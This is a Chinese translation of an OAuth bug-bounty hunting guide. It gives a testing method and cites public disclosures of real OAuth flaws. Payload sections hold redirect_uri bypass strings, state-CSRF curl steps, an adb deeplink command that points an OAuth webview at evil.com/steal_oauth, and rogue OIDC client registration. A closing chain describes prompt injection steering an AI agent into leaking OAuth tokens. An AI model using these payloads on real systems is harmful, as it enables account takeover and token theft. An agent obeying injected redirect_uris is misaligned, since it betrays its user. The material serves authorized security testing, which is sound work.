---
name: hunt-oauth
description: Hunting skill for oauth vulnerabilities. Built from 22 cited public bug bounty reports. Use when hunting oauth on any target.
sources: github, hackerone_public, salt_labs, descope, detectify_labs, harel_research
report_count: 22
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-oauth/SKILL.md](../../../../skills/hunt-oauth/SKILL.md)

## 皇冠明珠目标

OAuth 漏洞是 Web 安全中价值最高的漏洞类别之一，因为它们直接实现**账户接管、会话窃取和身份认证绕过**——这正是漏洞赏金项目支付最多赏金的三大项。

**最高价值目标：**

- **消费级身份提供商**（Google、Facebook、PayPal、Apple SSO 集成）——任何一处被攻陷都会级联影响所有依赖方
- **带有自定义深度链接 OAuth 处理程序的移动应用**——Android/iOS 的 intent 处理以松散著称
- **多租户 SaaS 平台**（GitLab、Reddit 量级的应用）——一个 OAuth 缺陷即可影响数百万账户
- **具有联邦登录的游戏/娱乐平台**（Rockstar、Oculus）——团队通常安全成熟度不足
- **企业 SSO 连接器**——关键基础设施，高严重性赏金

**支付最高的资产类型：**

- OAuth 授权端点（`/oauth/authorize`、`/connect/authorize`）
- 令牌交换端点（`/oauth/token`）
- 移动端深度链接处理程序（`push_notification_webview`、自定义 scheme URI）
- 社交登录回调处理程序（`/auth/callback`、`/oauth/callback`）

**典型赏金：** 视项目而定，$500–$20,000+；账户接管类发现项通常达到赏金上限。

---

## 攻击面信号

### 要挖掘的 URL 模式

```
/oauth/authorize
/oauth/token
/connect/authorize
/auth/callback
/oauth/callback
/login?redirect_uri=
/signin?next=
/auth?return_to=
/oauth/redirect
/push_notification_webview
```

### 表明存在 OAuth 的响应头

```
Location: https://accounts.example.com/oauth/...
Set-Cookie: oauth_state=
WWW-Authenticate: Bearer
Content-Type: application/json (with access_token in body)
```

### JavaScript 模式（在 JS bundle 中 grep）

```javascript
redirect_uri
client_id
response_type=code
response_type=token
state=
nonce=
oauth_token
access_token
push_notification_webview
deeplink
intent://
```

### 技术栈信号

- Android 应用在 `AndroidManifest.xml` 中含有处理 `http://` 或自定义 scheme URI 的 `intent-filter`
- 使用 Doorkeeper、OmniAuth、Devise（Ruby）、Passport.js（Node）、Spring Security OAuth 的应用
- 社交登录按钮（Google、Facebook、Apple）= 必然存在 OAuth 攻击面
- 存在 `.well-known/openid-configuration` = 完整的 OIDC 攻击面可用

---

## 逐步挖掘方法论

1. **枚举所有 OAuth 入口点**
   - 爬取应用中的 `/oauth`、`/connect`、`/auth`、`/login` 路径
   - 检查 `.well-known/openid-configuration` 和 `.well-known/oauth-authorization-server`
   - 反编译移动 APK：`apktool d app.apk`，并 grep `redirect_uri`、`intent://`、深度链接 scheme

2. **梳理完整的 OAuth 流程**
   - 捕获授权请求：记下 `client_id`、`redirect_uri`、`state`、`nonce`、`response_type`
   - 捕获回调：记下令牌/code 的落点，以及什么在验证 state/nonce

3. **测试 `redirect_uri` 校验（产出最高）**
   - 尝试精确主机绕过：`redirect_uri=https://legit.com.evil.com`
   - 尝试路径穿越：`redirect_uri=https://legit.com/callback/../../../evil`
   - 先在合法域名上寻找开放重定向，再串联进 OAuth
   - 尝试参数污染：`redirect_uri=https://legit.com&redirect_uri=https://evil.com`
   - 尝试编码字符：`%2F`、`%40`、`%23` 以混淆解析器

4. **测试 `state` 参数（CSRF）**
   - 完全移除 `state`——流程是否仍能完成？
   - 跨会话复用固定的 `state` 值
   - 检查 `state` 是在服务端校验还是仅在客户端校验

5. **测试 `nonce` 参数（重放/绕过）**
   - 从一个流程中捕获 nonce，尝试在另一个流程中重放
   - 检查令牌交换后是否校验 nonce
   - 测试 nonce 能否通过 referrer 泄露被提取（步骤 9）

6. **测试认证步骤的完整性**
   - 对于多步认证（例如邮箱验证 + OAuth）：能否直接跳到 `/oauth/token`？
   - 检查令牌端点是否接受部分认证状态（未验证的邮箱）

7. **挖掘 referrer 泄露**
   - OAuth 回调后令牌位于 URL fragment 或 query 中时，检查页面上的任何资源（图片、脚本、iframe）是否收到完整的 `Referer` 头
   - 特别关注认证后触发的语言切换器、分析调用、社交分享按钮

8. **测试移动端深度链接**
   - Android：构造恶意 intent URI，将 OAuth webview 重定向到攻击者控制的 URL
   - 检查深度链接处理程序在加载前是否校验 origin/host
   - 测试接受任意 URL 的 `push_notification_webview` 模式

9. **测试配置错误的客户端凭据**
   - 检查 `client_secret` 是否出现在 JS bundle 或 APK 资源中
   - 测试令牌端点在配合泄露的 `client_id`/`client_secret` 时是否接受任意 `redirect_uri` 值

10. **验证并记录**
    - 确认 state 未被校验 → CSRF 账户关联
    - 确认令牌落到攻击者域名 → 会话窃取
    - 确认邮箱验证可跳过 → 认证绕过
    - 报告前运行 Gate 0 检查

---

## Payload 与检测模式

### redirect_uri 绕过 payload

```
# Host confusion
https://evil.com#legit.com
https://legit.com.evil.com
https://legit.com@evil.com

# Path traversal
https://legit.com/oauth/callback/../../redirect?url=https://evil.com

# Open redirect chain (find open redirect on legit domain first)
https://legit.com/logout?next=https://evil.com

# Parameter pollution
?redirect_uri=https://legit.com/cb&redirect_uri=https://evil.com/cb

# URL encoded slashes
https://legit.com%2F@evil.com
https://legit.com%252F..%252F..evil.com
```

### State CSRF 测试

```bash
# Step 1: Initiate OAuth flow, capture state value
# Step 2: Drop request, use attacker account's link with victim's session
curl -v "https://target.com/oauth/authorize?client_id=APP&redirect_uri=https://target.com/cb&response_type=code&state=FIXED_VALUE"

# Step 3: Force victim to visit callback with attacker's code + fixed state
https://target.com/oauth/callback?code=ATTACKER_CODE&state=FIXED_VALUE
```

### 通过 Referrer 提取 Nonce

```bash
# After OAuth callback landing page, check outbound requests
# Look for Referer header containing access_token or code
curl -v "https://target.com/auth/callback?code=ABC&state=XYZ" \
  -H "Referer: https://evil.com" \
  --max-redirs 0

# Grep JS for outbound calls made on callback page
grep -r "fetch\|XMLHttpRequest\|img.src\|script.src" callback_page.html
```

### 移动端深度链接利用（Android）

```bash
# ADB exploit for push_notification_webview deeplink
adb shell am start -a android.intent.action.VIEW \
  -d "target-app://push_notification_webview?url=https://evil.com/steal_oauth"

# Craft intent URI for web-based exploit
<a href="intent://push_notification_webview?url=https://evil.com#Intent;scheme=target-app;package=com.target.app;end">Click</a>
```

### 令牌端点认证绕过

```bash
# Test unauthenticated token exchange (skip email verification)
curl -X POST https://target.com/oauth/token \
  -d "grant_type=authorization_code" \
  -d "code=CAPTURED_CODE" \
  -d "client_id=CLIENT_ID" \
  -d "redirect_uri=https://legit.com/callback"

# Test with unverified account credentials
curl -X POST https://target.com/oauth/token \
  -d "grant_type=password" \
  -d "username=unverified@evil.com" \
  -d "password=password123" \
  -d "client_id=CLIENT_ID"
```

### 侦察用 Grep 模式

```bash
# In APK/JS files
grep -r "redirect_uri\|client_secret\|oauth_token\|access_token\|push_notification" .
grep -r "intent://\|deeplink\|scheme://" .

# In Burp history
# Filter: URL contains "oauth" OR "token" OR "callback"
# Filter: Response contains "access_token" OR "code=" in Location header

# Check .well-known
curl https://target.com/.well-known/openid-configuration | python3 -m json.tool
```

### OIDC 发现与动态注册滥用

```bash
# Enumerate OIDC endpoints (esp. registration_endpoint)
curl -s https://idp/.well-known/openid-configuration | jq '{authorization_endpoint, token_endpoint, jwks_uri, registration_endpoint, response_types_supported}'

# If registration_endpoint is open, register a malicious client with attacker redirect_uri
curl -X POST https://idp/connect/register \
  -H "Content-Type: application/json" \
  -d '{"client_name":"legit-app","redirect_uris":["https://attacker/cb"]}'
```

### 跨客户端令牌混淆

```bash
# Mint token for client A, attempt replay on client B's API
TOKEN=$(curl -s https://idp/oauth/token \
  -d "code=$AUTH_CODE&client_id=CLIENT_A&client_secret=SECRET_A&redirect_uri=https://app-a.com/cb" | jq -r .access_token)

# Test if client B's API accepts the token (no audience validation)
curl https://api.app-b.com/admin -H "Authorization: Bearer $TOKEN"
```

### OIDC prompt=none 静默重新认证测试

```bash
# Test whether adding prompt=none to authorize request yields a token without user interaction
# Signals session fixation / silent auth abuse potential
curl -v "https://idp/authorize?client_id=APP&redirect_uri=https://app/cb&response_type=code&state=XYZ&prompt=none"
```

---

## 常见根本原因

1. **`redirect_uri` 校验薄弱**——开发者按前缀（`startsWith`）而非精确匹配来设置白名单，或将整个域名而不是具体路径加入白名单。同域名下的子路径开放重定向随后就成为完整的令牌窃取原语。

2. **`state` 参数缺失或未被校验**——开发者照着省略 CSRF 防护的基础教程来实现 OAuth，或仅在 JavaScript 客户端校验 state（很容易绕过）。

3. **交换后未校验 nonce**——请求中生成并发送了 nonce，但在 code 交换后从未与 ID token 比对，使重放攻击成为可能。

4. **服务端未强制执行认证步骤顺序**——团队实现了多步认证（注册 → 邮箱验证 → OAuth 授权），但服务端没有强制该顺序。令牌端点不检查前置步骤是否完成。

5. **令牌/code 位于 URL 且回调页面有出站请求**——开发者让用户落到 query string 中带令牌的回调页面，该页面随后发起分析、社交分享或 CDN 请求，通过 `Referer` 头泄露完整 URL。

6. **移动端深度链接处理程序信任所有输入 URL**——Android/iOS 开发者为推送通知流程构建 webview 包装器，却不校验加载的 URL 是否属于自家域名。

7. **OAuth 应用注册配置错误**——开发者注册通配符重定向 URI（`https://*.example.com/*`），或开发期间完全不限制，到了生产环境忘记收紧。

8. **客户端密钥嵌入移动应用**——把机密客户端凭据当作公开信息，使拿到密钥的攻击者能用任意重定向 URI 发起令牌请求。

9. **跨身份提供商的 OIDC `sub` 声明歧义**——接受多个 IdP（Google、Microsoft、Apple）登录的应用可能仅以 `sub` 标识账户而无 IdP 隔离。如果两个 IdP 为不同用户签发相同的 `sub`，其中一个 IdP 上的攻击者就能劫持关联到另一个 IdP 的账户。

---

## 绕过技术

### 防御方：精确匹配 `redirect_uri` 白名单

**绕过：** 在白名单域名本身上寻找开放重定向，然后把该 URL 用作 redirect_uri。OAuth 服务器校验了已注册域名 ✓，但开放重定向会把 code/token 弹到攻击者处。

```
redirect_uri=https://legit.com/logout?next=https://evil.com
```

### 防御方：要求提供 `state` 参数

**绕过：** 检查 state 是否只校验了*长度/格式*而未*与会话绑定*。使用固定且可预测的 state 值。同时检查是否强制 PKCE——若未强制，仅靠 state 检查不足以防止 code 注入。

### 防御方：仅通过 fragment 传递令牌（`response_type=token`）

**绕过：** 浏览器不会在 `Referer` 中发送 fragment，但回调页面上的 JavaScript 可能读取 `window.location.hash` 并传给分析服务，或通过 postMessage 发给父框架。拦截 postMessage 处理程序。

### 防御方：移动端深度链接的主机校验

**绕过：** 尝试 URL 编码（`https%3A//evil.com`）、双重编码、Unicode 规范化或空字节，以混淆校验器，同时底层 webview 仍能正确导航。

### 防御方：短期授权码

**绕过：** 若攻击者有快速接收器，referrer 泄露和开放重定向即使在短期 code 下也奏效。对于 CSRF，由受害者自己完成流程，因此时机不那么关键。

### 防御方：强制 PKCE

**绕过：** 检查 PKCE 是要求*所有*客户端还是仅特定客户端。遗留客户端或移动应用可能被豁免。省略 `code_challenge` 进行测试——若服务器仍签发令牌，说明未强制 PKCE。

### 防御方：Nonce 校验

**绕过：** 检查 nonce 是否只在 JavaScript 客户端校验。若签名未验证，则拦截并修改 ID token 的 nonce 声明（罕见，但在配置错误的实现中出现过）。还需测试 nonce 是否只在*初始*请求时校验而在令牌刷新时未校验。

---

## Gate 0 验证

写报告之前，回答全部三个问题：

**1. 攻击者此刻能做什么？**
要具体："我向受害者发送构造好的 URL → 受害者点击 → 其 OAuth code 重定向到我的服务器 → 我用 code 换取访问令牌 → 我现在已以受害者身份登录。"如果无法完成整条链，可能仅是信息类（informational）。

**2. 受害者损失了什么？**
最低门槛：受害者失去已认证会话（账户访问权）。更高门槛：受害者失去关联账户、支付方式、私有数据。如果攻击者仅得知受害者身份而未获得访问权，严重性会显著下降。

**3. 能否从零开始在 10 分钟内复现？**
打开一个无先前状态的全新浏览器/设备。如果仅凭你写下的步骤，能在 10 分钟内从"未认证"走到"已认证为受害者"，那么漏洞是真实的、可报告的。如果它需要幸运的时机、超出"点击链接"之外的特定受害者行为或网络位置，请明确记录这些依赖。

---

## 真实影响示例

### 场景 1：通过推送通知深度链接窃取移动端会话（PayPal/Venmo 模式）

攻击者发现该 Android 应用的推送通知处理程序在其深度链接 scheme 中接受任意 `url` 参数而不校验主机。攻击者使用应用的自定义 scheme 构造指向自己服务器的恶意 URL。当发送给受害者时（通过社会工程或已被攻陷的推送通知渠道），应用会打开 WebView 导航到攻击者服务器——后者随后发起 OAuth 流程，并在 OAuth 令牌返回此刻已由攻击者控制的"回调"时将其捕获。结果：支付平台上的完整账户接管，影响数百万用户。业务影响：未授权资金转移、关联支付方式和交易历史暴露。

### 场景 2：直接访问令牌端点绕过邮箱验证（GitLab 模式）

开发者使用未验证的邮箱地址创建账户。正常情况下平台会阻止完全访问，直到邮箱完成验证。然而 `/oauth/token` 端点不执行验证状态检查——它只校验凭据。攻击者直接用有效的（未验证）凭据调用 `/oauth/token`，获得具有完整作用域的 OAuth 令牌。该令牌通过所有下游授权检查。结果：完全的认证绕过，未验证/一次性邮箱账户获得完整平台访问权，彻底破坏邮箱验证这一安全控制。在 GitLab 这样的平台上规模化后，会影响 CI/CD 流水线访问、仓库访问和 API 使用。

### 场景 3：通过语言切换的 Referrer 头窃取 OAuth 令牌（Rockstar Games 模式）

Facebook 登录的 OAuth 回调页让用户落到 query string 中包含 `access_token` 的 URL。该页面包含一个语言切换控件，会发起 GET 请求更改语言偏好。此 GET 请求将完整页面 URL 作为 `Referer` 头一并发送——其中包含 Facebook 访问令牌。能读取服务器日志的攻击者（或攻陷语言切换端点的人，或拥有像素访问权的恶意广告主）从 Referer 日志中收割 Facebook OAuth 令牌。结果：攻击者可认证到受害者的 Facebook 账户以及任何接受该 Facebook 令牌的其他服务，构成跨平台账户接管。业务影响：GDPR/隐私违规、跨服务账户泄露、潜在监管责任。

---

## 已公开披露报告引用（补充 +9——2020-2024）

以下真实、经核实的漏洞赏金/协同披露案例将本技能扩展到原始 10 条内部引用之外。每个案例都是独立的 OAuth 子类，并在所引用文章中记录了可工作的 PoC。

11. **Semrush——IDN 同形异义 redirect_uri 绕过** ([H1 #861940](https://hackerone.com/reports/861940))
    - 子类：通过 Unicode 可混淆主机（同形异义字）绕过 `redirect_uri`
    - Payload：`redirect_uri=https://oauth.šemrush.com/cb`（punycode `xn--emrush-9jb.com`）——通过了校验器仅限拉丁字符的字符串检查
    - 根本原因：服务器把 `redirect_uri` 主机按 ASCII 字符串相等来校验，但比较前未将 Unicode → 混淆字符 → punycode 规范化
    - 披露：2020 年，公开赏金（金额未披露）；发现者 Yassine Aboukir

12. **Bohemia Interactive——redirect_uri 过滤器绕过（BiStudio）** ([H1 #405100](https://hackerone.com/reports/405100))
    - 子类：`redirect_uri` 校验绕过 → OAuth 令牌外泄
    - Payload：构造 redirect_uri 击败正则/前缀过滤器，使令牌落到攻击者主机；报告者将该绕过串联为完整的令牌泄露 PoC
    - 根本原因：redirect_uri 过滤器薄弱，在仍匹配预期模式的同时接受攻击者控制的主机
    - 年份：2018 年披露；仍是后续报告中引用的正则 redirect_uri 绕过经典案例

13. **pixiv——OAuth `redirect_uri` 中的路径穿越** ([H1 #1861974](https://hackerone.com/reports/1861974))
    - 子类：路径穿越 `redirect_uri` 绕过 → 授权码泄露
    - Payload：`redirect_uri=https://legit.pixiv.host/legit/../../attacker/cb`——服务器在校验之后才规范化
    - 根本原因：校验器检查原始字符串；下游 HTTP/浏览器处理 `../` 穿越并把 code 发送到攻击者路径
    - 披露：2023 年，**$2,000 赏金**，244 个赞——确认已支付

14. **Slack——OAuth2 redirect_uri 绕过（域名后缀）** ([H1 #2575](https://hackerone.com/reports/2575))
    - 子类：通过域名后缀/子域名混淆绕过 `redirect_uri` 校验
    - Payload：使用与注册主机后缀匹配的域名的 redirect_uri（例如 `slack.com.attacker.com`）击败了仅检查后缀的校验
    - 根本原因：使用 `endsWith()` / 后缀匹配而非严格主机相等
    - 披露：2013 年（基础性案例，现代 OAuth 培训材料仍引用）——Slack 公开赏金

15. **Booking.com（Facebook 社交登录）** ([Salt Labs writeup](https://salt.security/blog/traveling-with-oauth-account-takeover-on-booking-com))
    - 子类：三步链——白名单域名上的开放重定向 + redirect_uri 绕过 + `response_type` 交换 → 窃取 Facebook OAuth code/token → ATO
    - Payload：带 `redirect_uri=https://account.booking.com/<open-redirect>?next=https://attacker.tld/cb` 的 authorize URL，并切换 `response_type` 以通过 fragment 泄露令牌
    - 根本原因：校验器信任 `account.booking.com` 下的任意路径；该主机上的开放重定向把授权码弹到攻击者处
    - 披露：2023 年 3 月——协同披露，无公开赏金数字（约 500M MAU 暴露）

16. **Expo.io（`expo-auth-session`）——CVE-2023-28131** ([Salt Labs writeup](https://salt.security/blog/a-new-oauth-vulnerability-that-may-impact-hundreds-of-online-services))
    - 子类：作用域蔓延/未校验的 `returnUrl` 参数 → 跨应用 OAuth code 窃取（影响 expo-auth-session 社交登录的每个使用者）
    - Payload：攻击者向 OAuth 代理传入 `returnUrl=https://attacker.tld` → Expo 盲目把 Facebook/Google/Apple/Twitter code 转发给攻击者
    - 根本原因：框架级 OAuth 代理在转发社交 IdP 回调前未校验 `returnUrl` 主机
    - 披露：2023 年 5 月；CVSS 9.6；修复于 2023 年 2 月热修复，并于 2023 年 2 月 26 日弃用

17. **Microsoft Azure AD 多租户——"nOAuth"** ([Descope writeup](https://www.descope.com/blog/post/noauth))
    - 子类：通过未验证、可变的 `email` 声明进行的跨 IdP 账户接管（"Pass-The-Token" 等价物）
    - Payload：攻击者将 Azure AD 管理员配置文件的 `mail` 属性设为受害者地址 → 在按 email 声明标识用户的依赖方上点击 "Log in with Microsoft" → 立即 ATO
    - 根本原因：Microsoft 的 `email` 声明可变且未验证；依赖方将其视为主要标识符
    - 披露：2023 年 4 月 11 日报告，2023 年 6 月 20 日修复（缓解措施 + 新 `xms_edov` 声明）

18. **Grammarly / Vidio / Bukalapak——"Pass-The-Token" 社交登录** ([Salt Labs writeup](https://salt.security/blog/oh-auth-abusing-oauth-to-take-over-millions-of-accounts))
    - 子类：Facebook access_token 缺失受众/`aud` 校验 → 跨客户端令牌重放 → ATO
    - Payload：攻击者获取为 `attacker.app` 签发的 Facebook 令牌 → 将该令牌重放到 Grammarly/Vidio/Bukalapak 登录 API → 服务器通过 `/me` 拉取 FB 用户，找到受害者邮箱，签发受害者会话
    - 根本原因：依赖方用攻击者签发的令牌调用 Facebook `/me`，却从不校验令牌的 `app_id` 是否属于该依赖方
    - 披露：2023 年 10 月——协同披露，三个站点约 1B 账户暴露

19. **Zoom——OAuth "dirty dancing" 串联 ATO** ([Harel Security writeup](https://nokline.github.io/bugbounty/2024/06/07/Zoom-ATO.html))
    - 子类：`response_type=token` 交换 + 宽松的 `postMessage` 来源检查 + cookie-tossing → 通过 web_message 响应模式泄露授权码 → ATO + 摄像头/麦克风劫持
    - Payload：攻击者页面以 `response_type=code&response_mode=web_message` 打开 Zoom OAuth，由于窗口监听器接受任意 `*.zoom.us` 来源而拦截产生的 `postMessage` → 用 code 换取会话
    - 根本原因：postMessage 来源检查薄弱、`state` 缺少 CSRF 绑定，以及 `response_mode=web_message` 未强制精确来源就向父窗口返回 code 的组合
    - 披露：2023 年 10 月报告，2024 年 1 月修复，**$15,000 赏金**（Sudi / BrunoZero / H4R3L）

20. **Detectify Labs——"Dirty Dancing" 多厂商 OAuth 令牌泄露** ([Detectify writeup, F. Rosén](https://labs.detectify.com/writeups/account-hijacking-using-dirty-dancing-in-sign-in-oauth-flows/))
    - 子类：响应类型切换 + 无效 state 怪癖 + 第三方 JS gadget 链 → 无需 XSS 的 OAuth code/token 泄露
    - Payload：攻击者在仅校验 `code` 的端点上强制 `response_type=token`；结合回调页上过于宽松的 postMessage 监听器和 URL 存储 gadget，通过跨源读取窃取令牌
    - 根本原因：OAuth 服务器容忍 response_type 降级/交换；回调页通过宽松的 postMessage 接收器泄露 `window.location`
    - 披露：2022 年 7 月——多厂商（Apple、Microsoft、Slack 等）；PortSwigger Top 10 Web Hacks 2022 第 1 名

---

## 浏览器解析 vs 服务端解析——redirect_uri 前缀匹配绕过的形态

服务端的 `redirect_uri` 前缀匹配缺陷是把 OAuth code 落到攻击者处的**必要非充分**条件。服务器检查通过是一道闸门；浏览器实际跨源导航是另一道。两者行为不同。在把发现项写成链 → ATO 之前，始终要确认两者。

| 服务端 `redirect_uri` 校验器                                    | 攻击 URL                                  | 服务端 `startswith()` | 浏览器实际主机                                                                                                   | 可利用？                          |
| --------------------------------------------------------------- | ----------------------------------------- | --------------------- | ---------------------------------------------------------------------------------------------------------------- | --------------------------------- |
| prefix = `https://acme.example`（无斜杠）                       | `https://acme.example@evil.com/cb`        | 通过                  | evil.com（按 WHATWG URL 解析——`@` 是 userinfo 分隔符，位于 `://` 后第一个 `/` 之前）                             | **是**                            |
| prefix = `https://acme.example/`（尾部斜杠）                    | `https://acme.example/@evil.com/cb`       | 通过                  | **acme.example**（现在 `@` 位于第一个 `/` 之后，因此 WHATWG 将其解析为路径字符）                                 | **否**——浏览器停留在 acme.example |
| prefix = `https://acme.example`（子串匹配）                     | `https://acme.example.evil.com/cb`        | 通过                  | acme.example.evil.com（子域名扩展——`.evil.com` 扩展了主机）                                                      | **是**                            |
| prefix = `https://acme.example/`（尾部斜杠，服务端规范化 `..`） | `https://acme.example/../../@evil.com/cb` | 通过原始 startswith   | acme.example（服务端规范化路径；即使不规范化，浏览器也会做路径规范化）                                           | 通常**否**                        |
| prefix = `https://acme.example/`（Chromium 特定）               | `https://acme.example/\@evil.com/cb`      | 通过                  | host 取决于浏览器——Chromium 将 `\` 转为 `/`，于是变成 `https://acme.example//@evil.com/cb` 并停留在 acme.example | 通常**否**                        |

**操作规则：** WHATWG URL 解析器（自 2018 年以来所有现代浏览器使用）只在 authority 部分解析 userinfo——即**在 `://` 之后的第一个 `/` 之前**。一旦路径开始，`@` 只是一个普通字符。服务端的字符串 startswith 检查不模拟这一点——它们会放行那些浏览器随后会路由到合法主机的 URL。

**始终用无头浏览器（Playwright / Puppeteer / 真实浏览器）测试最终导航，然后再把 OAuth 发现项写成 ATO 链。** 服务端接受 + 浏览器端停留在合法主机 = **不是** ATO。已在 `docs/verification/phase3-playwright-browser-execution.md` 的 Test 29 中实际验证。

---

## 相关技能与利用链

- **`hunt-subdomain`**——影响最大的单条 OAuth 利用链。链原语：OAuth `redirect_uri` 校验器接受任意 `*.target.com` 子域名 + 侦察发现 `dev-staging.target.com` CNAME 指向已弃用的 Heroku/S3/Azure 应用 → 认领悬空子域名 → 在那里托管 OAuth 回调接收器 → 构造 `/oauth/authorize?redirect_uri=https://dev-staging.target.com/cb` → 受害者点击 → 授权码落到攻击者认领的子域名 → 换取令牌 → ATO。redirect_uri 白名单之所以通过，是因为该子域名"合法地"处于 target.com 控制之下。
- **`hunt-ato`**——OAuth state-CSRF 是通过账户关联实现 ATO 的教科书式原语。链原语：`state` 参数缺失或未绑定会话 + 受害者已登录 target.com + 攻击者从自己的账户发起 OAuth 流程，在交换前捕获 `code` + 构造带攻击者 code 的回调 URL → 迫使受害者访问 → 受害者的 target.com 会话现在关联到攻击者的 Google/Facebook 身份 → 攻击者通过 Google 登录 → 掌控受害者账户。
- **`hunt-llm-ai`**——面向 AI agent 的现代 OAuth 流程（ChatGPT 插件、Claude MCP 服务器、agentic copilot）复用 OAuth 2.1 + PKCE。链原语：agentic AI 从文档中的间接提示注入接受 `redirect_uri` → 模型构造带攻击者回调的 OAuth authorize URL → 用户以为这是 agent 自身的流程而点击"批准" → 令牌通过工具调用外泄到攻击者域名。
- **`hunt-saml`**——当 OAuth 叠在 SAML IdP 之上时，IdP 层的 XSW 成为 OAuth ATO 路径。链原语：在断言校验后签发 OAuth 令牌的 SAML SP + 对断言的 XSW 攻击把 `NameID` 改为管理员用户 → SP 签发携带管理员身份的 OAuth 令牌 → OAuth 作用域的 API 授予管理员访问权。
- **`security-arsenal`**——当精确匹配校验迫使你先在白名单域名上寻找开放重定向时，取出 OAuth `redirect_uri` 绕过表（主机混淆 `legit.com@evil.com`、`legit.com.evil.com`、路径穿越、参数污染、编码斜杠 `%2F`、fragment 注入 `#legit.com`）和开放重定向链目录。
- **`triage-validation`**——在把一个实际上不泄露令牌的 OAuth"开放重定向"（只泄露 `state` 参数，或回调页 URL 中不含凭据）声明为 Critical 之前，先运行 Pre-Severity Gate。仅 state 泄露是 Low；令牌/code 泄露并成功演示交换是 Critical。交换 code 这一步不可省略。
